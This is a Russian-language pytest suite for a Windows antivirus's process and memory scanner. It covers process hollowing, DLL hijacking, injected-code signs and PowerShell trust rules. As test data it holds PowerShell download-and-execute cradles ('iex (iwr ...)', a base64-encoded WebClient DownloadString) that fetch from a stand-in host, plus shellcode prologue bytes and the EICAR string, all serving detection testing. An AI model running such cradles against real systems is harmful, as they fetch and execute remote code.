"""Тесты этапа 5: процессы и память.

Ничего опасного не запускается. «Внедрённый код» создаёт testkit/memsim.py — и только в собственной памяти:
копия PE-заголовка kernel32.dll в RWX-памяти, поток с кодом Sleep(INFINITE), строка EICAR, один байт nop
в выравнивании int3 своего python.exe. После теста процесс завершается и память освобождает Windows.
"""
import io
import os
import subprocess
import sys
import threading
import tracemalloc
from pathlib import Path

import pefile
import pytest

import cli
from avcore import cmdline, memory, processes as PR, report
from avcore.config import BUNDLED_RULES
from avcore.db import Database
from avcore.models import Severity
from avcore.signatures import YaraEngine

ROOT = Path(__file__).resolve().parent.parent
SYS32 = cmdline.SYSTEM32
UNSIGNED = {"status": "unsigned", "code": 0x800B0100, "catalog": False, "ms": False, "signer": "", "root": "",
            "root_sha1": "", "leaf_sha1": "", "leaf_sha256": ""}
TEST_RULE = """
rule MemSim_Test_Marker {
    meta:
        description = "тестовая метка для проверки YARA по памяти"
        score = 90
    strings:
        $a = "EICAR-STANDARD-ANTIVIRUS-TEST-FILE"
    condition:
        $a
}
"""


def test_regions_and_device_paths():
    regs = [memory.Region(0x1000, 0x1000, 0x20, memory.MEM_PRIVATE),
            memory.Region(0x5000, 0x2000, 0x04, memory.MEM_PRIVATE)]
    assert memory.find_region(regs, 0x1800) is regs[0] and memory.find_region(regs, 0x6FFF) is regs[1]
    assert memory.find_region(regs, 0x3000) is None and memory.find_region(regs, 0x10) is None
    assert regs[0].exec and not regs[0].write and regs[1].write and not regs[1].exec
    assert not memory.Region(0, 0x1000, 0x20 | memory.PAGE_GUARD, memory.MEM_PRIVATE).exec
    assert memory.dos_path(r"\Device\Mup\srv\share\a.dll") == r"\\srv\share\a.dll"
    dev, drive = next((d, l) for d, l in memory._devices() if l.lower() == SYS32[:3].lower())
    assert memory.dos_path(dev + r"Windows\x.dll").lower() == (drive + r"Windows\x.dll").lower()


def test_region_signs():
    with open(os.path.join(SYS32, "kernel32.dll"), "rb") as f:
        head = f.read(4096)
    assert any(s.startswith("PE-заголовок") for s in PR.region_signs(head))
    assert any("x64-загрузчика" in s for s in PR.region_signs(b"\xfc\x48\x83\xe4\xf0\xe8" + b"\0" * 64))
    cs = PR.region_signs(b"MZARUH" + head[6:])
    assert any("Cobalt Strike" in s for s in cs) and not any(s.startswith("PE-заголовок") for s in cs)
    assert PR.region_signs(b"\0" * 4096) == [] and PR.region_signs(b"MZ" + b"\0" * 100) == []


def test_parent_rules():
    P = PR.Proc
    procs = {p.pid: p for p in [
        P(10, 0, "wininit.exe", "", "", "", 1), P(11, 10, "services.exe", "", "", "", 2),
        P(12, 11, "svchost.exe", "", "", "", 3),            # норма
        P(20, 0, "explorer.exe", "", "", "", 1), P(21, 20, "svchost.exe", "", "", "", 5),   # самозванец
        P(22, 21, "lsass.exe", "", "", "", 6),              # копия lsass от чужого процесса
        P(30, 0, "WINWORD.EXE", "", "", "", 1), P(31, 30, "powershell.exe", "", "", "", 7),
        P(40, 0, "evil.exe", "", "", "", 9), P(41, 40, "svchost.exe", "", "", "", 4),     # PID родителя занят позже
    ]}
    r = PR.parent_rules(procs)
    assert set(r) == {21, 22, 31}
    assert r[21][0][0] == 40 and "explorer.exe" in r[21][0][1]
    assert r[22][0][0] == 50 and "Office" not in r[22][0][1]
    assert "макрос" in r[31][0][1]


PS = os.path.join(SYS32, r"WindowsPowerShell\v1.0\powershell.exe")
SIGNED = {**UNSIGNED, "status": "valid", "code": 0, "signer": "Anthropic, PBC"}
MS = {**SIGNED, "ms": True, "signer": "Microsoft Windows"}
WEAK_CMD = f'"{PS}" -NoProfile -ExecutionPolicy Bypass -Command "iex $script"'      # так запускает Claude Code


def _judge(command, chain, child_created=50):
    """Вердикт powershell с цепочкой родителей [(имя, путь, подпись, создан)], ближайший первым."""
    P = PR.Proc
    ancestors = [P(100 + i, 101 + i, name, path, "", "", created) for i, (name, path, _, created) in enumerate(chain)]
    trusts = {PS.lower(): MS, **{path.lower(): t for _, path, t, _ in chain}}
    look = lambda path: (None, trusts.get(path.lower()))
    p = P(99, 100, "powershell.exe", PS, command, "", child_created)
    return PR.judge(p, ancestors[0] if ancestors else None, None, look, chain=ancestors)[0]


def test_weak_command_signs_from_signed_program_ignored():
    claude = ("claude.exe", r"C:\Users\u\AppData\Local\Programs\claude\claude.exe", SIGNED, 10)
    cmd = ("cmd.exe", os.path.join(SYS32, "cmd.exe"), MS, 20)
    assert _judge(WEAK_CMD, [claude]) is None
    assert _judge(WEAK_CMD, [cmd, claude]) is None                   # через cmd — доверие от того, кто запустил cmd
    explorer = ("explorer.exe", os.path.join(cmdline.WINDIR, "explorer.exe"), MS, 10)
    assert _judge(WEAK_CMD, [explorer]) is not None                  # ярлык или двойной щелчок — не доверие
    assert _judge(WEAK_CMD, [("svchost.exe", os.path.join(SYS32, "svchost.exe"), MS, 10)]) is not None   # задача
    assert _judge(WEAK_CMD, [("tool.exe", r"C:\Users\u\Downloads\tool.exe", UNSIGNED, 10)]) is not None
    assert _judge(WEAK_CMD, [claude], child_created=5) is not None   # PID родителя занят позже — родитель чужой


def test_wow64_module_paths_are_real():
    """32-битный процесс загрузил DLL по пути system32 (так NVIDIA внедряет nvspcap.dll): файл берётся из SysWOW64,
    а загрузчик записывает system32 — модуль казался удалённым. Путь модуля должен указывать на реальный файл."""
    wow = os.path.join(cmdline.WINDIR, "SysWOW64")
    ps32 = os.path.join(wow, r"WindowsPowerShell\v1.0\powershell.exe")
    dll = "msvbvm60.dll"                    # среда VB6 — только 32-битная, в system32 её нет
    if not os.path.exists(os.path.join(wow, dll)) or os.path.exists(os.path.join(SYS32, dll)) or not os.path.exists(ps32):
        pytest.skip(f"нужен {dll} только в SysWOW64 и 32-битный PowerShell")
    script = ("$k = Add-Type -MemberDefinition '[DllImport(\"kernel32.dll\", CharSet=CharSet.Unicode)] public static "
              "extern IntPtr LoadLibraryW(string p);' -Name K -Namespace W -PassThru; "
              f"if ($k::LoadLibraryW('{os.path.join(SYS32, dll)}') -ne 0) {{ 'ok' }}; [Console]::Out.Flush(); "
              "Start-Sleep 30")
    proc = subprocess.Popen([ps32, "-NoProfile", "-Command", script], stdout=subprocess.PIPE, text=True,
                            creationflags=0x08000000)
    try:
        assert proc.stdout.readline().strip() == "ok"
        with memory.Process(proc.pid) as mp:
            path = next(m[2] for m in mp.modules() if os.path.basename(m[2]).lower() == dll)
        assert os.path.exists(path) and "\\syswow64\\" in path.lower(), path
    finally:
        proc.kill()


def test_signature_checked_for_file_over_size_limit(tmp_path):
    """Файл больше лимита не сканируется, но подпись проверяется: по ней доверие запустившей программе
    (claude.exe — 360 МБ, больше лимита проверки)."""
    from avcore import files
    db = Database(tmp_path / "av.db")
    try:
        scanner = files.FileScanner(db, YaraEngine([BUNDLED_RULES], tmp_path / "c"), quick_filter=False, max_size=1024,
                                    use_cache=False, dedup_links=False)
        out, t = files.inspect_file(scanner, os.path.join(SYS32, "notepad.exe"))
    finally:
        db.close()
    assert out.analysis is None and out.skipped and "больше лимита" in out.skipped.reason
    assert t and t["status"] == "valid" and t["ms"]


def _enc(script: str) -> str:
    import base64
    return f'"{PS}" -NoProfile -EncodedCommand ' + base64.b64encode(script.encode("utf-16-le")).decode()


def test_strong_command_signs_always_found():
    claude = ("claude.exe", r"C:\Users\u\AppData\Local\Programs\claude\claude.exe", SIGNED, 10)
    commands = [f'"{PS}" -ep bypass -c "iex (iwr https://example.test/a.ps1)"',
                _enc("IEX (New-Object Net.WebClient).DownloadString('https://example.test/a')"),   # загрузка внутри
                f'"{PS}" -EncodedCommand QUJDREVGR0hJSktMTU5PUA==']     # не раскодировать в текст — содержимое скрыто
    for command in commands:
        f = _judge(command, [claude])
        assert f is not None and f.severity >= Severity.LOW, command


def test_decoded_command_judged_by_content():
    """Раскодированная -EncodedCommand оценивается по содержимому: так передают скрипты Claude Code и VS Code."""
    claude = ("claude.exe", r"C:\Users\u\AppData\Local\Programs\claude\claude.exe", SIGNED, 10)
    explorer = ("explorer.exe", os.path.join(cmdline.WINDIR, "explorer.exe"), MS, 10)
    harmless = _enc("$ErrorActionPreference='SilentlyContinue'; [Console]::In.ReadToEnd() | Out-Null")
    assert _judge(harmless, [claude]) is None
    assert _judge(harmless, [explorer]) is not None                  # из ярлыка — по-прежнему подозрительно


@pytest.mark.parametrize("path", [os.path.join(cmdline.WINDIR, "SysWOW64", "kernel32.dll"),
                                  os.path.join(SYS32, "notepad.exe")])
def test_image_diff_applies_relocations(path):
    if not os.path.exists(path):
        pytest.skip("нет файла")
    disk = open(path, "rb").read()
    pe = pefile.PE(data=disk)
    base = pe.OPTIONAL_HEADER.ImageBase + 0x1230000          # загружен не по своему адресу — нужны поправки
    img = bytearray(pe.get_memory_mapped_image(ImageBase=base))
    read = lambda a, n: bytes(img[a - base:a - base + n])
    changed, compared, _ = PR.image_diff(read, base, io.BytesIO(disk))
    assert changed == 0 and compared > 0
    text = next(s for s in pe.sections if s.Characteristics & PR.SCN_EXECUTE)
    img[text.VirtualAddress + 100] ^= 0xFF
    assert PR.image_diff(read, base, io.BytesIO(disk))[0] == 1


def test_image_diff_parses_only_needed_relocations():
    """Поправки адресов разбираются только для сравниваемого диапазона. У больших EXE (Electron) их миллионы:
    полный список кортежей на каждый процесс занимал сотни МБ при проверке памяти."""
    path = os.path.join(SYS32, "mshtml.dll")          # ≈270 тыс. поправок
    if not os.path.exists(path):
        pytest.skip("нет файла")
    disk = open(path, "rb").read()
    pe = pefile.PE(data=disk, fast_load=True)
    text = next(s for s in pe.sections if s.Characteristics & PR.SCN_EXECUTE)
    lo, hi = text.VirtualAddress + 0x3000, text.VirtualAddress + 0x5000
    full = sorted(PR.relocations(io.BytesIO(disk), pe))
    assert len(full) > 100_000
    assert sorted(PR.relocations(io.BytesIO(disk), pe, lo, hi)) == [r for r in full if lo <= r[0] < hi]
    del full
    tracemalloc.start()
    try:
        PR.image_diff(lambda a, n: bytes(n), pe.OPTIONAL_HEADER.ImageBase + 0x1230000, io.BytesIO(disk), (lo, hi))
        peak = tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()
    assert peak < 4 * 2**20, peak                      # таблица поправок с диска (≈0,6 МБ), а не список из всех


def test_pid_reuse_detected():
    """Процесс из снимка завершился, его PID достался новому — память нового не приписывается старому."""
    me = os.getpid()
    created = memory.system_processes()[me][1]
    with memory.Process(me, created) as p:
        assert p.image_base()
    with pytest.raises(OSError) as e:
        memory.Process(me, created + 1)
    assert e.value.winerror == 87


def test_live_cmd_process(tmp_path):
    """Настоящий cmd.exe: командная строка как есть, снимок процессов, секция fothk не считается перехватом."""
    if b"fothk" not in [s.Name.rstrip(b"\0") for s in pefile.PE(os.path.join(SYS32, "cmd.exe"), fast_load=True).sections]:
        pytest.skip("в этой версии Windows у cmd.exe нет секции fothk")
    line = f'"{os.path.join(SYS32, "cmd.exe")}" /q /k "rem  "a  b""'
    proc = subprocess.Popen(line, stdin=subprocess.PIPE, stdout=subprocess.DEVNULL, creationflags=0x08000000)
    try:
        procs, threads = PR.snapshot()
        me = procs[os.getpid()]
        assert threading.get_native_id() in threads[os.getpid()] and me.command
        p = procs[proc.pid]
        assert p.ppid == os.getpid() and p.name.lower() == "cmd.exe" and p.command == line
        with memory.Process(proc.pid) as h:
            regions = h.regions()
            assert PR.hollowing(h, regions, p.exe) == []
            assert h.mapped_file(h.image_base()).lower() == p.exe.lower()
            assert any(m.lower() == os.path.join(SYS32, "kernel32.dll").lower()
                       for m in (cmdline.normalize(x[2]) for x in h.modules()))
    finally:
        proc.kill()
        proc.wait(10)


def test_module_signs():
    P = PR.Proc
    lsass, svc, exp, ps = (P(1, 0, "lsass.exe", "", "", "", 0), P(2, 0, "svchost.exe", "", "", "", 0),
                           P(3, 0, "explorer.exe", "", "", "", 0), P(4, 0, "powershell.exe", "", "", "", 0))
    dll = r"C:\Tools\x.dll"
    assert PR._module_signs(dll, UNSIGNED, [lsass])[0][0] == 60
    assert PR._module_signs(dll, UNSIGNED, [svc])[0][0] == 35
    assert PR._module_signs(dll, UNSIGNED, [exp])[0][0] == 15
    assert PR._module_signs(dll, UNSIGNED, [ps]) == []                    # универсальный хост
    ngen = os.path.join(cmdline.WINDIR, r"assembly\NativeImages_v4.0.30319_64\System\abc\System.ni.dll")
    assert PR._module_signs(ngen, UNSIGNED, [svc]) == []
    user = os.path.join(cmdline.USERS_DIR, r"bob\AppData\Local\Temp\x.dll")
    assert [p for p, _ in PR._module_signs(user, UNSIGNED, [svc])] == [35, 20]
    twin = os.path.join(cmdline.USERS_DIR, r"bob\AppData\Local\App\version.dll")
    assert any(p == 30 and "подмена DLL" in r for p, r in PR._module_signs(twin, None, []))
    assert PR._module_signs(os.path.join(cmdline.PROGRAM_DIRS[0], r"App\version.dll"), None, []) == []
    assert cmdline.system_twin(os.path.join(cmdline.USERS_DIR, r"bob\AppData\Roaming\System32\svchost.exe"))
    assert not cmdline.system_twin(os.path.join(SYS32, "svchost.exe"))


def test_memsim_detected(tmp_path, monkeypatch):
    """Сквозная проверка: безвредный имитатор → находка «Высокий» со всеми признаками; CLI возвращает 1."""
    rules = tmp_path / "rules"
    rules.mkdir()
    (rules / "memsim.yar").write_text(TEST_RULE, encoding="utf-8")
    proc = subprocess.Popen([sys.executable, str(ROOT / "testkit" / "memsim.py")], stdin=subprocess.PIPE,
                            stdout=subprocess.PIPE, text=True)
    try:
        line = proc.stdout.readline()        # «PID n ready …» — PID настоящего интерпретатора (лаунчер venv — родитель)
        assert " ready " in line, line
        pid = int(line.split()[1])
        db = Database(tmp_path / "av.db")
        try:
            r = PR.scan(db, YaraEngine([BUNDLED_RULES, rules], tmp_path / "rules.compiled"), max_size=64 * 2**20,
                        workers=2, use_cache=False, pids=[pid])
        finally:
            db.close()
        mine = [f for f in r.findings if f.evidence.get("pid") == pid]
        assert len(mine) == 1, [f.title for f in r.findings]
        f = mine[0]
        text = "\n".join(f.reasons)
        assert f.severity == Severity.HIGH and f.action == "review" and f.module == "processes"
        for want in ("PE-заголовок", "(RWX)", "EICAR", "MemSim_Test_Marker", "поток(и) начали работу",
                     "код главного модуля изменён в памяти: 1 байт"):
            assert want in text, want
        row = next(i for i in r.inventory["processes"] if i["pid"] == pid)
        assert row["memory"].startswith("без файла") and row["verdict"] == "Высокий"
        assert "Процессы (" in report.render_html(r)

        monkeypatch.setenv("AV_DATA_DIR", str(tmp_path / "data"))
        assert cli.main(["--data-dir", str(tmp_path / "data"), "memory", "--pid", str(pid)]) == 1
        assert list((tmp_path / "data" / "reports").glob("*.html"))
    finally:
        proc.stdin.close()
        try:
            proc.wait(15)
        except subprocess.TimeoutExpired:
            proc.kill()


def _memsim_reasons(tmp_path, mode: str) -> str:
    proc = subprocess.Popen([sys.executable, str(ROOT / "testkit" / "memsim.py"), mode], stdin=subprocess.PIPE,
                            stdout=subprocess.PIPE, text=True)
    try:
        line = proc.stdout.readline()
        assert " ready " in line, line
        pid = int(line.split()[1])
        db = Database(tmp_path / "av.db")
        try:
            r = PR.scan(db, YaraEngine([BUNDLED_RULES], tmp_path / "rules.compiled"), max_size=64 * 2**20,
                        workers=2, use_cache=False, pids=[pid])
        finally:
            db.close()
        return "\n".join(x for f in r.findings if f.evidence.get("pid") == pid for x in f.reasons)
    finally:
        proc.stdin.close()
        try:
            proc.wait(15)
        except subprocess.TimeoutExpired:
            proc.kill()


def test_self_remap_is_not_hollowing(tmp_path):
    """Копия своего образа (как защита от читов Roblox Hyperion) — не подмена; чужой заголовок — подмена."""
    text = _memsim_reasons(tmp_path, "remap")
    for wrong in ("process hollowing", "поток(и) начали работу", "(RWX)"):
        assert wrong not in text, text
    assert "process hollowing" in _memsim_reasons(tmp_path, "hollow")


def test_module_copy_is_not_injection(tmp_path):
    """Точная копия кода DLL в памяти без файла (Hyperion так делает с ntdll) — не внедрение; копия с чужим кодом
    на месте старта потока — внедрение."""
    assert _memsim_reasons(tmp_path, "dllcopy") == ""
    assert "поток(и) начали работу" in _memsim_reasons(tmp_path, "dllpatch")


def test_full_scan_on_this_pc(tmp_path):
    """Все процессы живой системы: без внутренних ошибок; свой процесс не проверяется; отчёт строится."""
    db = Database(tmp_path / "av.db")
    try:
        r = PR.scan(db, YaraEngine([BUNDLED_RULES], tmp_path / "rules.compiled"), max_size=20 * 2**20, workers=8)
    finally:
        db.close()
    inv = r.inventory["processes"]
    assert len(inv) > 30 and r.stats["processes_memory"] > 5 and r.stats["modules"] > 100
    assert os.getpid() not in {i["pid"] for i in inv}
    assert any(i["name"].lower() == "explorer.exe" for i in inv)
    assert not [s for s in r.skipped if "внутренняя ошибка" in s.reason]
    assert "Процессы (" in report.render_html(r)
